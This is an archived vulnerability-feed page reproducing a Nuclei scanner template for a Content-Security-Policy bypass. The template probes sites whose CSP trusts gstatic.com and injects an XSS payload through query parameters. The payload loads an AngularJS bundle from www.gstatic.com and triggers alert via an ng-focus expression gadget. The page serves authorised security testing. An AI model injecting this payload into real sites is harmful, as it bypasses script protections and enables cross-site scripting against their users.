---
title: 'gstatic-angular-csp-bypass: Content-Security-Policy Bypass - GStatic Angular'
cve: ''
severity: 中危
type: ''
vendor: ''
product: GStatic Angular
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/gstatic-angular-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/IMo2CzbAX2xtgjviKTT751xm0J4HB7zou9q5EAIHn2jlXt_2B4nRzonTljmtZI3vKM17px0sHXmT_oQIfGJiJZivFXJtAgBeOp09iPeRW3--zreM7lMxLqr9
references:
- https://s4e.io/tools/gstatic-angular-content-security-policy-bypass-scanner
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://blog.huli.tw/2022/09/01/en/angularjs-csp-bypass-cdnjs/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
---

# gstatic-angular-csp-bypass: Content-Security-Policy Bypass - GStatic Angular

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IMo2CzbAX2xtgjviKTT751xm0J4HB7zou9q5EAIHn2jlXt_2B4nRzonTljmtZI3vKM17px0sHXmT_oQIfGJiJZivFXJtAgBeOp09iPeRW3--zreM7lMxLqr9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：GStatic Angular
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: gstatic-angular-csp-bypass

info:
  name: Content-Security-Policy Bypass - GStatic Angular
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,gstatic-angular,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "gstatic.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: gstatic_angular_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="//www.gstatic.com/fsn/angular_js-bundle1.js"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "gstatic_angular_csp_xss == true"
# digest: 490a004630440220541884f2502bc9ca1f3b1dbfa27c2924b871cff9709d4c16ee9a2dab8055a84c02201b28a42394842f9b543c0e72ce74811f3abe1f5b260a4d45ea36569b63d7f709:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gstatic-angular-csp-bypass-content-security-policy-bypass-gstatic-angular.yaml`](../../pocs/2025/2025_gstatic-angular-csp-bypass-content-security-policy-bypass-gstatic-angular.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/gstatic-angular-csp-bypass.yaml
- https://s4e.io/tools/gstatic-angular-content-security-policy-bypass-scanner
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://blog.huli.tw/2022/09/01/en/angularjs-csp-bypass-cdnjs/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
